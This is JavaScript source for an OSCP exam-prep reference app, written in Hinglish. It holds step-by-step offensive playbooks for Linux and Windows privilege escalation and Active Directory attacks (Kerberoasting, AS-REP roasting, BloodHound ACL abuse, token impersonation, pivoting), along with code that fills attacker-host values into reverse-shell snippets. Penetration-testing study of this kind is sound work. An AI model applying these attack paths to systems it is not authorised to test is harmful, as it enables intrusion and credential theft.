window.__OSCP_CORE_STAGE__='base';

const PLAYBOOKS=[{"name": "Linux Web → Root", "icon": "🐧", "signal": "80/443 + Linux host", "flow": ["Web/vhost enumeration karo", "Config/source/backup disclosure dhoondho", "Credential reuse → SSH ya app foothold", "Local host phir se enumerate karo", "sudo → SUID → caps → cron/systemd → services → creds", "Containers/NFS/custom app check karo", "Kernel/package CVE SABSE AAKHIR me"], "tags": ["[WEB:ENUM]", "[LINUX:TREE]", "[CREDS:FANOUT]"]}, {"name": "Windows Standalone", "icon": "▣", "signal": "445/3389/5985 ya Windows shell", "flow": ["Credentials SMB/WinRM/RDP par validate karo", "Stable shell lo", "whoami /priv + groups", "SYSTEM services/tasks check karo", "Writable ACL / registry / DLL-PATH check karo", "DPAPI / saved credentials / LAPS check karo", "Driver/kernel SABSE AAKHIR me"], "tags": ["[PORT:445]", "[WIN:TREE]", "[WIN:SEIMPERSONATE]"]}, {"name": "AD Set → DC", "icon": "🏰", "signal": "88 + 389 + 445 + domain context", "flow": ["Domain/DC/DNS/time confirm karo", "SMB shares + LDAP users/groups/computers dekho", "AS-REP / SPNs", "BloodHound graph banao", "ACL / delegation / AD CS", "Lateral movement → naya host", "Local privesc + credential discovery karo", "DC path milne tak graph phir se enumerate karo"], "tags": ["[AD:FLOW]", "[AD:KERBEROS]", "[AD:BLOODHOUND]", "[AD:ADCS]"]}, {"name": "Credential Reuse Cascade", "icon": "🔑", "signal": "Koi bhi password/hash/key/token mile to", "flow": ["Local hai ya domain — pehle classify karo", "SMB → shares/admin check karo", "WinRM / RDP", "MSSQL / SSH / web", "LDAP/Kerberos visibility check karo", "Naya host ya privilege mila?", "Turant phir se enumerate karo"], "tags": ["[CREDS:FANOUT]"]}, {"name": "Pivoted Internal Host", "icon": "🛣️", "signal": "Naya route/internal-only service", "flow": ["Kya pivot host destination tak pahunch sakta hai?", "Ligolo/Chisel/SSH/Socat me se chuno", "Exact subnet route/forward add karo", "DNS se pehle IP reachability verify karo", "Normal service enumeration chalao", "Naye host ko fresh machine samjho", "Route + session tracker me record karo"], "tags": ["[PIVOT:FLOW]", "[PIVOT:LIGOLO]", "[ERROR:PIVOT]"]}, {"name": "Web Foothold Decision", "icon": "🌐", "signal": "HTTP service, koi obvious exploit nahi", "flow": ["Pehle sahi host/vhost pakdo", "Source/robots/sitemap/headers dekho", "Content + files + backups dhoondho", "Authentication/reset/session test karo", "Parameters/API/upload test karo", "Clue ko SQLi/LFI/upload/SSRF/SSTI/etc. se map karo", "Exploit tabhi, jab prerequisites validate ho jayein"], "tags": ["[WEB:ENUM]", "[EXPLOIT:GATE]"]}, {"name": "Custom Linux Binary", "icon": "⚙️", "signal": "Unknown SUID/root-run app", "flow": ["file + permissions + owner check karo", "strings + --help", "ldd/readelf", "strace/ltrace", "Relative command? config? library? plugin? temp file?", "Writable dependency + privileged trigger hai?", "Bina nuksan validate karo → phir exploit"], "tags": ["[LINUX:SUID]", "[LINUX:PATH]", "[LINUX:PLUGIN]"]}, {"name": "Windows Service PrivEsc", "icon": "🛠️", "signal": "Privileged service + weak dependency", "flow": ["Service account confirm karo", "Change-config rights check karo", "Executable/parent ACL check karo", "Unquoted candidate path check karo", "DLL load/search path check karo", "Start/restart/trigger kar sakte ho?", "Validate karo + rollback path bacha ke rakho"], "tags": ["[WIN:SERVICE]", "[WIN:DLL]"]}];
const DECODER=[["sudo -l me NOPASSWD binary dikha", "High-priority privileged execution candidate hai", "GTFOBins/manual features dekho; ye env/args/files jo control karta hai wo check karo", "Seedha kernel par mat kudo", "[LINUX:SUDO]"], ["Unknown SUID binary", "Custom privileged application hai", "file → strings → ldd → strace/ltrace → writable dependency", "Unknown hai matlab exploitable hai — ye mat maan lo", "[LINUX:SUID]"], ["Unusual Linux capability mili", "Capability security boundary cross kar sakti hai", "Exact binary + capability ka matlab + controllable arguments confirm karo", "Sirf capability ka naam root nahi deta", "[LINUX:CAPABILITIES]"], ["Root cron/systemd writable target execute karta hai", "High-signal scheduled privileged execution hai", "Owner/ACL + trigger/timing + exact executed target confirm karo", "Proof/rollback plan se pehle modify mat karo", "[LINUX:SYSTEMD]"], ["docker/lxd group me ho", "Host-resource control mil sakta hai", "Socket/group/mount/privileged container access check karo", "Docker installed hai ≠ root mil gaya", "[LINUX:CONTAINER]"], ["Writable NFS export par no_root_squash hai", "Strong NFS privilege path candidate hai", "Mount/write/UID behavior aur target ka trust model confirm karo", "Sirf NFS export kaafi nahi hai", "[LINUX:NFS]"], ["SeImpersonatePrivilege Enabled hai", "Token impersonation path candidate hai", "Exact Windows build + service context + zaroori RPC/service primitive confirm karo", "Har Potato andha-dhundh mat chalao", "[WIN:SEIMPERSONATE]"], ["SYSTEM service + writable executable/dir", "High-signal service privesc hai", "ACL + account + restart/trigger confirm karo", "Agar koi candidate writable nahi hai to unquoted path bekaar hai", "[WIN:SERVICE]"], ["SYSTEM scheduled task + writable script/binary", "Scheduled privileged execution hai", "Exact target + ACL + trigger confirm karo", "Unrelated task files mat badlo", "[WIN:TASK]"], ["SeBackupPrivilege mila", "Protected file-read capability hai", "Privilege enabled hai aur usable backup/read path hai — confirm karo", "Privilege mila ≠ SYSTEM apne aap mil gaya", "[WIN:BACKUP]"], ["Procmon me DLL ke liye NAME NOT FOUND dikha", "DLL search-order ka mauka ho sakta hai", "Privileged process + writable load directory + architecture/name confirm karo", "Sirf missing DLL exploitable nahi hoti", "[WIN:DLL]"], ["LAPS deployed hai", "Local admin password management maujood hai", "Check karo ki tumhara principal relevant attribute sach me padh sakta hai ya nahi", "Deployment hai ≠ password padh sakte ho", "[WIN:LAPS]"], ["88 + 389 + 445 + 53", "Strong AD/DC signature hai", "Services ko ek hi domain environment samjho; DC/DNS/time confirm karo", "Har port ko alag-alag enumerate mat karo", "[AD:FLOW]"], ["AS-REP roastable user mila", "Offline Kerberos credential path hai", "Material request karo, sahi lage to offline crack karo, result reuse karo", "Crack ho hi jayega — ye mat maan lo", "[AD:KERBEROS]"], ["Service account par SPN hai", "Kerberoast candidate hai", "Service ticket request karo aur password strength offline evaluate karo", "SPN hai ≠ weak password pakka hai", "[AD:KERBEROS]"], ["BloodHound me GenericAll / GenericWrite dikha", "Object control mil sakta hai", "Exact source→target edge aur allowed action validate karo", "Graph edge hai ≠ DA apne aap mil gaya", "[AD:ACL]"], ["AD CS installed hai", "Certificate Services maujood hain", "Enabled/vulnerable templates aur effective rights enumerate karo", "AD CS installed hai ≠ ESC path hai", "[AD:ADCS]"], ["nxc SMB admin/Pwn3d dikha raha hai", "Remote administrative capability hone ki sambhavna hai", "Remote-exec path aur scope/local-vs-domain context confirm karo", "Sirf authentication success admin nahi hota", "[AD:LATERAL]"], ["KRB_AP_ERR_SKEW error aaya", "Kerberos clock mismatch hai", "Attacker/DC time compare karo; DNS/DC identification aur time sync theek karo", "Pehle attack syntax debug mat karo", "[ERROR:KRB_SKEW]"], ["SMB chal raha hai par WinRM fail hai", "Credentials valid ho sakte hain par WinRM unauthorized/unreachable hai", "5985/5986 + Remote Management Users/admin policy check karo", "Password turant discard mat karo", "[ERROR:WINRM]"], ["HTTP 403 aaya", "Resource ho sakta hai par access context blocked hai", "Vhost/auth/path/method/normalization/backend differences verify karo", "30 minute random-header spraying me mat lagao", "[ERROR:403]"], ["TLS certificate me doosra hostname dikha", "Ye vhost/application ka clue ho sakta hai", "Hostname resolution add karo aur us host ko enumerate karo", "Sirf raw IP test karte mat raho", "[WEB:ENUM]"], ["Shell ke baad internal-only listener dikha", "Nayi attack surface hai", "Locally access karo ya pivot se route karo; owning process/service pehchano", "External Nmap me na dikhna expected hai", "[PIVOT:FLOW]"], ["Sirf version par CVE hit mila", "Ye sirf ek hypothesis hai", "Exact build/config/module/arch/prerequisites + matching PoC chahiye", "Version string ko exploitability ke barabar kabhi mat samjho", "[EXPLOIT:GATE]"]];
/* V19 has one search source: the reference the operator can actually see.
   Rebuild from the live DOM so text cannot drift from a hidden blob. */
function buildSearchItems(){
 const items=[],seen=new Set();
 for(const node of document.querySelectorAll('#referenceRoot details[id],#referenceRoot h2[id],#referenceRoot h3[id],#referenceRoot h4[id]')){
  if(seen.has(node.id))continue;seen.add(node.id);
  const summary=node.firstElementChild?.tagName==='SUMMARY'?node.firstElementChild:null;
  const heading=!summary&&/^H[2-4]$/.test(node.tagName||'');
  let context=[node];
  if(heading){
   let cur=node.nextElementSibling;
   while(cur&&!/^H[2-4]$/.test(cur.tagName||'')&&!cur.matches?.('details[id]')){context.push(cur);cur=cur.nextElementSibling}
  }
  const text=context.map(x=>x.textContent||'').join('\n').trim();
  items.push({
   title:(summary?.textContent||node.textContent||node.id).trim(),
   anchor:node.id,
   tags:[...new Set([...text.matchAll(/\[[A-Z0-9:_.-]+\]/g)].map(x=>x[0]))],
   text,
   kind:'detail'
  });
 }
 /* #459/#503: methodology/desks are static template sections outside
   #referenceRoot, never indexed; add one search item per section + heading,
   routed by view (not by reference anchor). */
 const viewSections=[
  ['methodologyView','Best OSCP Methodology'],
  ['privescUnifiedView','Privilege Escalation — Ek Jagah'],
  ['adHubView','Active Directory — Ek Jagah'],
  ['methodTreesView','Method Trees'],
  ['serviceRouterView','Service Router']
 ];
 const tagOf=txt=>[...new Set([...(txt||'').matchAll(/\[[A-Z0-9:_.-]+\]/g)].map(x=>x[0]))];
 for(const [viewId,label] of viewSections){
  const sec=document.getElementById(viewId);if(!sec)continue;
  const full=(sec.textContent||'').replace(/\s+/g,' ').trim();
  if(full)items.push({title:label,anchor:viewId,view:viewId,tags:[...tagOf(full),...label.toLowerCase().split(/\s+/)],text:full,kind:'view'});
  for(const h of sec.querySelectorAll('h2,h3')){
   const t=(h.textContent||'').trim();if(!t)continue;
   const ctx=(h.closest('div,section,article,details')?.textContent||t).replace(/\s+/g,' ').trim().slice(0,2000);
   items.push({title:t+' — '+label,anchor:h.id||viewId,view:viewId,tags:tagOf(ctx),text:ctx,kind:'view'});
  }
 }
 return items;
}
let SEARCH_ITEMS=[];
let SEARCH_ITEMS_READY=false;
function ensureSearchItems(){
 if(!window.OSCP_REFERENCE_READY){window.OSCP_REFERENCE?.start?.();return SEARCH_ITEMS;}
 if(!SEARCH_ITEMS_READY){SEARCH_ITEMS=buildSearchItems();SEARCH_ITEMS_READY=true;window.OSCP_SEARCH_INDEX_READY=true;}
 return SEARCH_ITEMS;
}
window.OSCP_SEARCH_INDEX={ensure:ensureSearchItems,ready:()=>SEARCH_ITEMS_READY,count:()=>SEARCH_ITEMS.length};
/* R2-442: the reference hydrates in chunks; rebuild the search index once,
   150 ms after the LAST ready event, instead of a full DOM walk per chunk. */
let __refReadyT=null;
document.addEventListener('oscp-reference-ready',()=>{clearTimeout(__refReadyT);__refReadyT=setTimeout(()=>{SEARCH_ITEMS_READY=false;window.OSCP_SEARCH_INDEX_READY=false;const q=document.getElementById('globalSearch')?.value.trim();if(q)renderSearch(q)},150)});

const STORE='oscp_v16_';
const defaultSettings={TARGET:'',LHOST:'',LPORT:'4444',DOMAIN:'',DC:'',DC_IP:'',USERNAME:'',PASSWORD:''};
let settings={...defaultSettings,...safeStoredRecord(STORE+'settings',{})};
settings.PASSWORD=''; // always session-only
let persistSecrets=safeStoreGet(STORE+'persistSecrets','0')==='1';
let tapFeedback=safeStoreGet(STORE+'tapFeedback','0')==='1'; // tap feedback (sound + vibration), off by default — same STORE+ pattern as persistSecrets
let sessionSecrets={};
let sessionOnlyTargetIds=new Set(); // Roast #477 (2 Dec 2026): target ids whose secrets came from a legacy (v6-v12) migration in this boot — session-only until the user edits the creds field. saveTargets() must not re-persist them from sessionSecrets just because persistSecrets is on.
let targets=safeStoredArray(STORE+'targets');
const storedEvidenceTimer=safeStoredRecord(STORE+'evidenceTimer',{});
let timer={running:!!storedEvidenceTimer.running,started:Number.isFinite(+storedEvidenceTimer.started)?+storedEvidenceTimer.started:0,elapsed:Number.isFinite(+storedEvidenceTimer.elapsed)?Math.max(0,+storedEvidenceTimer.elapsed):0,tick:null,limitMinutes:Number.isFinite(+storedEvidenceTimer.limitMinutes)?Math.min(120,Math.max(10,Math.round(+storedEvidenceTimer.limitMinutes))):20,targetKey:String(storedEvidenceTimer.targetKey||''),limitFired:false,pausedAtLimit:false,ackLimit:null,lastTick:Number.isFinite(+storedEvidenceTimer.lastTick)?+storedEvidenceTimer.lastTick:0};
if(timer.running&&timer.started>Date.now()){console.warn('[OSCP] Evidence timer start was in the future — clamped to now.');timer.started=Date.now()}
if(timer.running&&!timer.started){timer.running=false;timer.started=0}
/* R2-500: one shared sleep-compensation threshold for both timers (the
   Stuck timer uses the same helper with a fallback if core loads late). */
window.OSCP_SLEEP_GAP_MS=60000;
window.oscpSleepShift=function(nowMs,lastTick){return(lastTick&&nowMs-lastTick>window.OSCP_SLEEP_GAP_MS)?nowMs-lastTick:0};

const $=s=>document.querySelector(s), $$=s=>[...document.querySelectorAll(s)];
function toast(s){const t=$('#toast');t.textContent=s;t.classList.add('show');setTimeout(()=>t.classList.remove('show'),Math.min(8000,Math.max(1500,String(s).length*60)))}
if(window.__OSCP_CORRUPT_STORAGE__.length)setTimeout(()=>toast(`Recover ho gaya: ${window.__OSCP_CORRUPT_STORAGE__.length} malformed saved-state entr${window.__OSCP_CORRUPT_STORAGE__.length===1?'y':'ies'} — app safe defaults ke saath start hua. Details ke liye Session diagnostics dekho.`),1500);
async function copyText(s){try{if(navigator.clipboard&&navigator.clipboard.writeText){await navigator.clipboard.writeText(s);return true}}catch(e){}try{const ta=document.createElement('textarea');ta.value=s;ta.style.position='fixed';ta.style.opacity='0';document.body.appendChild(ta);ta.focus();ta.select();const ok=document.execCommand('copy');ta.remove();return ok}catch(e){return false}}
/* R2 #885 (2 Dec 2026): a toast alone is not proof a copy worked — a missed
   or overwritten toast looks like success (the Bank pattern, exam-bank.js
   copyCommand #727, writes the failure into a persistent node too).
   setCopyStatus(anchor, ok, okText, failText) writes the outcome into one
   persistent <span class="copyStatus" role="status"> placed right after the
   anchor element (the button/cell that started the copy). The node is kept
   on the anchor, so a second copy from the same caller reuses it instead of
   stacking nodes; its text stays until the next copy from that caller, so a
   failure is still visible after the toast is gone. Success is reported
   too, so the node never shows a stale failure after a later good copy.
   Every copy path in the app reports through this helper, directly or via
   guardedCopyText's opts.statusEl. */
function setCopyStatus(anchor,ok,okText,failText){
 if(!anchor||!anchor.parentNode)return false;
 let n=anchor.__oscpCopyStatus;
 if(!n||!n.isConnected){n=document.createElement('span');n.className='copyStatus';n.setAttribute('role','status');anchor.__oscpCopyStatus=n;anchor.parentNode.insertBefore(n,anchor.nextSibling);}
 n.textContent=ok?('✓ '+(okText||'Copy ho gaya')):('✗ '+(failText||'Copy blocked — text manually select karo'));
 return !!ok;
}
function switchView(id){$$('.view').forEach(v=>v.classList.toggle('active',v.id===id));$$('.navbtn').forEach(b=>b.classList.toggle('active',b.dataset.view===id));window.scrollTo({top:0,behavior:'auto'});if(id==='searchView') renderSearch($('#globalSearch').value);}
$$('.navbtn').forEach(b=>b.onclick=()=>switchView(b.dataset.view));

/* #481: Ctrl/Cmd+K must not yank focus out of an open modal (Bank, Stuck,
   Palette, Index, Note) or out of another editable field. */
document.addEventListener('keydown',e=>{if((e.ctrlKey||e.metaKey)&&e.key.toLowerCase()==='k'){if(document.querySelector(window.OSCP_MODAL_SELECTOR||'.v26Backdrop.open, #examHelpBackdrop.open, #examBankModal.open, #quickNoteBackdrop.open, #examIndexBackdrop.open, #examResetModal.open'))return;if(e.target&&e.target!==$('#globalSearch')&&e.target.closest?.('input,textarea,select,[contenteditable]'))return;e.preventDefault();$('#globalSearch').focus();$('#globalSearch').select();}});
let searchInputTimer=0;
const SEARCH_INPUT_DEBOUNCE_MS=120;
function scheduleSearchInput(value){
 clearTimeout(searchInputTimer);
 const q=String(value||'');
 searchInputTimer=setTimeout(()=>{
  if(q.trim()){
   if($('#searchView').classList.contains('active'))renderSearch(q);
   else switchView('searchView');
  }else if($('#searchView').classList.contains('active'))renderSearch('');
 },SEARCH_INPUT_DEBOUNCE_MS);
}
$('#globalSearch').addEventListener('input',e=>scheduleSearchInput(e.target.value));

function normCore(s){if(window.OSCP_SEARCH_CORE?.norm)return window.OSCP_SEARCH_CORE.norm(s);return (s||'').toLowerCase().replace(/[^a-z0-9:_\-\[\]\.\/ ]+/g,' ').replace(/\s+/g,' ').trim()}
function fuzzyScore(item,q){if(window.OSCP_SEARCH_CORE?.fuzzyScore)return window.OSCP_SEARCH_CORE.fuzzyScore(item,q);q=normCore(q).trim();if(!q)return 0;const _t=q.split(/\s+/).filter(Boolean);if(_t.length>8)q=_t.slice(0,8).join(' ');const title=normCore(item.title),tags=normCore((item.tags||[]).join(' ')),body=normCore(item.text);let score=0;if(title===q)score+=100;if(tags.includes(q))score+=80;if(title.includes(q))score+=55;if(body.includes(q))score+=20;const toks=q.split(/\s+/).filter(Boolean);for(const t of toks){if(tags.includes(t))score+=25;if(title.includes(t))score+=18;if(body.includes(t))score+=5;}return score}
function esc(s){return window.OSCP_UTILS.escapeHtml(s)}
function validRecordId(v){return typeof v==='string'&&/^[A-Za-z0-9._:-]{1,160}$/.test(v)}
function plainRecord(v){return !!v&&typeof v==='object'&&!Array.isArray(v)}
async function resolveReferenceAnchor(anchor,timeout=12000){
 const direct=document.getElementById(anchor);if(direct)return direct;
 const deadline=Date.now()+Math.max(500,Number(timeout)||12000);
 while(Date.now()<deadline){
  const now=document.getElementById(anchor);if(now)return now;
  try{
   const api=window.OSCP_REFERENCE;
   if(api?.waitForAnchor){const el=await api.waitForAnchor(anchor,{timeout:Math.max(500,deadline-Date.now())});if(el)return el;if(api.error?.())break}
   else api?.start?.();
  }catch(_){}
  await new Promise(r=>setTimeout(r,40));
 }
 return document.getElementById(anchor);
}
function expandReferenceAncestors(el){
 const details=[];let cur=el;
 while(cur){if(cur.tagName==='DETAILS')details.push(cur);cur=cur.parentElement}
 details.reverse().forEach(d=>{d.open=true});
 return details.length;
}
function openRef(anchor){
 /* #811/#812: fail fast on unknown anchors instead of a silent 12 s poll.
    The known set is the search index (same payload the anchor test checks)
    plus every id already in the main document. If the anchor lives inside
    one of the two AD iframe documents, deep-link into that view instead —
    openRef can never reach iframe ids from the main document. */
 try{
  const frameHit=(()=>{for(const id of ['bloodhoundAclView','adCommandsQuickRefView']){try{const f=document.getElementById(id)?.querySelector('iframe');if(f?.contentDocument?.getElementById(anchor))return id}catch(_){}}return ''})();
  if(frameHit){switchView(frameHit,{anchor});return Promise.resolve(true)}
  let known=null;try{if(window.OSCP_REFERENCE_READY)known=ensureSearchItems().map(x=>x.anchor)}catch(_){known=null}
  if(known&&!known.includes(anchor)&&!document.getElementById(anchor)){
   const msg='Reference section nahi mila: '+anchor+' — anchor check karo, ya AD iframe sections ke liye BloodHound ACL / AD Commands kholo.';
   toast(msg);try{const l=safeStoredArray('oscp_v16_attemptLedger');l.push({at:new Date().toISOString(),action:'openRef failed',target:anchor});safeStoreSet('oscp_v16_attemptLedger',JSON.stringify(l.slice(-50)))}catch(_){}try{window.OSCP_RUNTIME_DIAGNOSTICS?.record?.('openRef failed',anchor)}catch(_){} /* #906: failed jumps surface in Session diagnostics */ return Promise.resolve(false);
  }
 }catch(_){}
 switchView('referenceView');
 return resolveReferenceAnchor(anchor).then(el=>{
  if(!el){toast('Reference section load nahi ho saka: '+anchor);try{window.OSCP_RUNTIME_DIAGNOSTICS?.record?.('openRef failed',anchor)}catch(_){}return false}
  expandReferenceAncestors(el);
  el.scrollIntoView({behavior:'smooth',block:'start'});el.classList.add('highlight');setTimeout(()=>el.classList.remove('highlight'),1800);
  return true;
 }).catch(e=>{console.error('[OSCP] openRef failed',anchor,e);toast('Reference navigation fail ho gaya: '+anchor);try{window.OSCP_RUNTIME_DIAGNOSTICS?.record?.('openRef failed',anchor)}catch(_){}try{const l=safeStoredArray('oscp_v16_attemptLedger');l.push({at:new Date().toISOString(),action:'openRef failed',target:anchor});safeStoreSet('oscp_v16_attemptLedger',JSON.stringify(l.slice(-50)))}catch(_){}return false});
}

const quick=[['🐧','Linux shell mila','[LINUX:TREE]'],['▣','Windows shell mila','[WIN:WORKFLOW]'],['🏰','Domain creds mile','[AD:FLOW]'],['🎫','Rubeus / tickets','Rubeus'],['👤','AD usernames mile','[AD:USERNAMES]'],['🔑','Password / hash mila','[CREDS:FANOUT]'],['🌐','Web target hai','[WEB:ENUM]'],['🛣️','Internal subnet mila','[PIVOT:FLOW]'],['POTATO','SeImpersonate','[WIN:SEIMPERSONATE]'],['⚙️','Custom SUID mila','[LINUX:SUID]'],['📸','Proof chahiye','[EVIDENCE:PACKET]']];
$('#quickActions').innerHTML=quick.map(x=>`<button class="quick" data-q="${x[2]}"><b>${x[0]} ${x[1]}</b><br><span class="muted">${x[2]}</span></button>`).join('');$$('.quick').forEach(b=>b.onclick=()=>{$('#globalSearch').value=b.dataset.q;switchView('searchView');scheduleSearchInput(b.dataset.q)});

function saveSettings(){const persistent={...settings};delete persistent.PASSWORD;const prev=JSON.stringify(safeStoredJSON(STORE+'settings',null));const ok=safeStoreSet(STORE+'settings',JSON.stringify(persistent));renderPlaceholders();applyPlaceholders();renderEvidenceTemplate();if(!ok)toast('Settings save FAIL — browser storage available nahi hai');else if(JSON.stringify(persistent)!==prev)toast('Placeholders apply ho gaye')}
const fields=[['TARGET','Target IP'],['LHOST','LHOST'],['LPORT','LPORT'],['DOMAIN','Domain'],['DC','DC hostname'],['DC_IP','DC IP'],['USERNAME','Username']];
function renderSettings(){ $('#settingsGrid').innerHTML=fields.map(([k,l])=>`<div class="field"><label>${l}</label><input data-setting="${k}" autocomplete="off" spellcheck="false" value="${esc(settings[k]||'')}"></div>`).join('');$$('[data-setting]').forEach(i=>i.oninput=()=>settings[i.dataset.setting]=i.value);$('#persistSecrets').checked=persistSecrets;$('#tapFeedback').checked=tapFeedback;}
function renderPlaceholders(){const keys=['TARGET','LHOST','LPORT','DOMAIN','DC','DC_IP','USERNAME'];$('#placeholderChips').innerHTML=keys.map(k=>`<span class="chip">${k}: ${esc(settings[k]||'—')}</span>`).join('')+`<span class="chip">SECRETS: sirf Credential Matrix / Command Builder me</span>`;}
function substitute(raw){
 let s=String(raw??'');const m={TARGET:settings.TARGET,LHOST:settings.LHOST,LPORT:settings.LPORT,DOMAIN:settings.DOMAIN,DC:settings.DC,DC_IP:settings.DC_IP,USERNAME:settings.USERNAME};
 // Replace explicit value placeholders only. Never rewrite command keywords, shell // variable names (for example `export DOMAIN=...` / `set LHOST ...`), `%USERNAME%`,
 // or conceptual labels such as TARGET/DOMAIN in decision trees.
 /* R2-513: <IP> is prose, not a placeholder — the old list rewrote it inside
    explanatory text. $TARGET / TARGET_IP / <TARGET> still substitute. */
 const explicit=[[/\$TARGET\b|\bTARGET_IP\b|<TARGET>/g,m.TARGET],[/\$IP\b/g,m.TARGET],[/\$LHOST\b|<LHOST>/g,m.LHOST],[/\$LPORT\b|<LPORT>/g,m.LPORT],[/\$DOMAIN\b|<DOMAIN>/g,m.DOMAIN],[/\$DC_IP\b|<DC_IP>/g,m.DC_IP],[/\$DC\b|<DC>/g,m.DC],[/\$USERNAME\b|<USERNAME>/g,m.USERNAME]];
 for(const [re,v] of explicit)if(v)s=s.replace(re,v);
 // A few legacy snippets use bare placeholders as URL/UNC or payload values.
 // Replace only the value position so the surrounding command grammar stays intact.
 if(m.TARGET)s=s.replace(/(https?:\/\/)TARGET(?=[:/\s'\"]|$)/g,`$1${m.TARGET}`);
 if(m.LHOST){s=s.replace(/(https?:\/\/)LHOST(?=[:/\s'\"]|$)/g,`$1${m.LHOST}`).replace(/(\\\\)LHOST(?=[\\/])/g,`$1${m.LHOST}`).replace(/(\/dev\/tcp\/)LHOST(?=\/)/g,`$1${m.LHOST}`).replace(/\bLHOST=LHOST\b/g,`LHOST=${m.LHOST}`).replace(/\bset\s+LHOST\s+LHOST\b/gi,`set LHOST ${m.LHOST}`);}
 if(m.LPORT){s=s.replace(/\bLPORT=LPORT\b/g,`LPORT=${m.LPORT}`).replace(/\bset\s+LPORT\s+LPORT\b/gi,`set LPORT ${m.LPORT}`);}
 if(m.USERNAME)s=s.replace(/(-u\s+)(?:user)(\b)/g,`$1${m.USERNAME}$2`).replace(/DOMAIN\/user/g,(m.DOMAIN||'DOMAIN')+'/'+m.USERNAME);
 return s;}
let __prepareCodeQueued=false,__prepareCodeDirty=false;
function prepareCode(){
 /* R2-514: a call while a pump is running used to return early and strand the
    new blocks (queued stayed true, new blocks never processed). Record the
    dirty flag and restart with a fresh block list when the pump finishes. */
 if(__prepareCodeQueued){__prepareCodeDirty=true;return}
 __prepareCodeQueued=true;
 const blocks=[...document.querySelectorAll('#referenceRoot pre')].sort((a,b)=>{const inView=e=>{const r=e.getBoundingClientRect();return r.top<innerHeight&&r.bottom>0?0:1};return inView(a)-inView(b)});let i=0;
 /* R2-514: expose a ready count — TOTAL is the block list for this run,
    DONE advances each tick, so a stalled pump is visible (DONE < TOTAL)
    instead of a bare not-ready flag. */
 window.OSCP_CODE_BLOCKS_TOTAL=blocks.length;window.OSCP_CODE_BLOCKS_DONE=0;
 const pump=()=>{
  const end=Math.min(i+24,blocks.length);
  for(;i<end;i++){
   const pre=blocks[i];if(!pre.isConnected)continue; /* detached by a re-render — skip */
   const code=pre.querySelector('code');if(!code)continue;
   if(!code.dataset.raw)code.dataset.raw=code.textContent;
   code.textContent=substitute(code.dataset.raw);
   if(!pre.querySelector('.copybtn')){const b=document.createElement('button');b.className='copybtn noPrint';b.textContent='Copy karo';b.onclick=async()=>{if(pre.dataset.copyPlain==='true'){const ok=await copyText(code.textContent);setCopyStatus(b,ok,'Configuration copy ho gaya','Browser ne copy block kiya — text manually select karo');toast(ok?'Configuration copy ho gaya':'Browser ne copy block kiya — text manually select karo');return}await guardedCopyText(code.textContent,'Reference snippet',null,{allowPlaceholders:false,statusEl:b})};pre.appendChild(b)}
  }
  window.OSCP_CODE_BLOCKS_DONE=i;
  if(i<blocks.length)setTimeout(pump,0);else{__prepareCodeQueued=false;window.OSCP_CODE_BLOCKS_READY=true;if(__prepareCodeDirty){__prepareCodeDirty=false;prepareCode()}}
 };
 setTimeout(pump,0);
}
function applyPlaceholders(){ $$('#referenceRoot pre code').forEach(code=>{if(code.dataset.raw)code.textContent=substitute(code.dataset.raw)});}

function applySecretPersistence(want){persistSecrets=!!want;safeStoreSet(STORE+'persistSecrets',persistSecrets?'1':'0');saveTargets();if(typeof saveOps==='function')saveOps();return persistSecrets}
function applyTapFeedback(want){tapFeedback=!!want;safeStoreSet(STORE+'tapFeedback',tapFeedback?'1':'0');return tapFeedback}
$('#saveSettings').onclick=saveSettings;$('#persistSecrets').onchange=e=>{const want=!!e.target.checked;if(want&&!confirm('Secrets is browser me persist karun?\n\nIsse target/credential secret fields is profile ke localStorage me plaintext me store honge. Session-only secrets + encrypted backup behtar hai, jab tak tum ye risk saaf taur par accept na karo.')){e.target.checked=false;return}applySecretPersistence(want);toast(want?'Secret persistence on — plaintext localStorage ka risk accept kiya gaya':'Secret persistence off — saved target aur credential secret fields saaf kar diye gaye')};
$('#tapFeedback').onchange=e=>{applyTapFeedback(e.target.checked);toast(e.target.checked?'Tap feedback on — buttons par short tone + vibration':'Tap feedback off')};
$('#tapFeedbackTest').onclick=()=>{try{if(window.OSCP_HAPTICS&&typeof window.OSCP_HAPTICS.preview==='function')window.OSCP_HAPTICS.preview();}catch(_){}};
function resetSettingsOnly(){
 if(!confirm('Sirf placeholder/settings reset karun? Targets, credentials, evidence, reports aur recovery snapshots bache rahenge. Secret persistence disable ho jayega.'))return;
 settings={...defaultSettings};settings.PASSWORD='';
 applySecretPersistence(false);
 applyTapFeedback(false);
 const persistent={...settings};delete persistent.PASSWORD;safeStoreSet(STORE+'settings',JSON.stringify(persistent));
 renderSettings();renderPlaceholders();applyPlaceholders();renderEvidenceTemplate();
 toast('Settings reset ho gaye — exam data bacha raha');
}
$('#resetSettingsOnly').onclick=resetSettingsOnly;

const statusKeys=[['tcp','Full TCP'],['udp','Useful UDP'],['web','Web/vhost'],['creds','Creds test kiye'],['foothold','Foothold mila'],['local','local.txt'],['privesc','PrivEsc'],['proof','proof.txt']];
function renderTargets(){if(!targets.length){$('#targetList').innerHTML='<div class="card muted gridEmpty">Abhi koi target nahi hai. Ek add karo aur checklist use karo taaki enumeration miss na ho.</div>';return}$('#targetList').innerHTML=targets.map(t=>`<div class="target" data-id="${esc(t.id)}"><div class="targetHead"><div><div class="targetTitle">${esc(t.ip||'Naya target')} ${t.host?'· '+esc(t.host):''}</div><div class="muted">${esc(t.role)}</div></div><button class="btn bad delTarget">Delete karo</button></div><div class="row" style="margin-top:8px"><input class="tIP" placeholder="IP" value="${esc(t.ip)}"><input class="tHost" placeholder="hostname" value="${esc(t.host)}"><select class="tRole"><option>unknown</option><option>linux</option><option>windows</option><option>web</option><option>ad-member</option><option>dc</option><option>pivot</option></select></div><div class="checks">${statusKeys.map(([k,l])=>`<label class="check"><input class="tCheck" data-k="${k}" type="checkbox" ${t.status[k]?'checked':''}> ${l}</label>`).join('')}</div><div class="field"><label>Credentials / auth material ${persistSecrets?'(locally persist kiya gaya)':'(sirf session — reload ke baad nahi bachega)'}</label><textarea class="tCreds" autocomplete="off" spellcheck="false" placeholder="user : secret / hash / key source">${esc(sessionSecrets[t.id]??t.creds??'')}</textarea></div><div class="field"><label>Interesting evidence / notes</label><textarea class="tNotes" placeholder="ports, files, groups, internal listeners, hypotheses…">${esc(t.notes)}</textarea></div><div class="field"><label>Agli 3 actions</label>${[0,1,2].map(i=>`<input class="tNext" data-i="${i}" placeholder="${i+1}." value="${esc(t.next[i]||'')}">`).join('')}</div></div>`).join('');
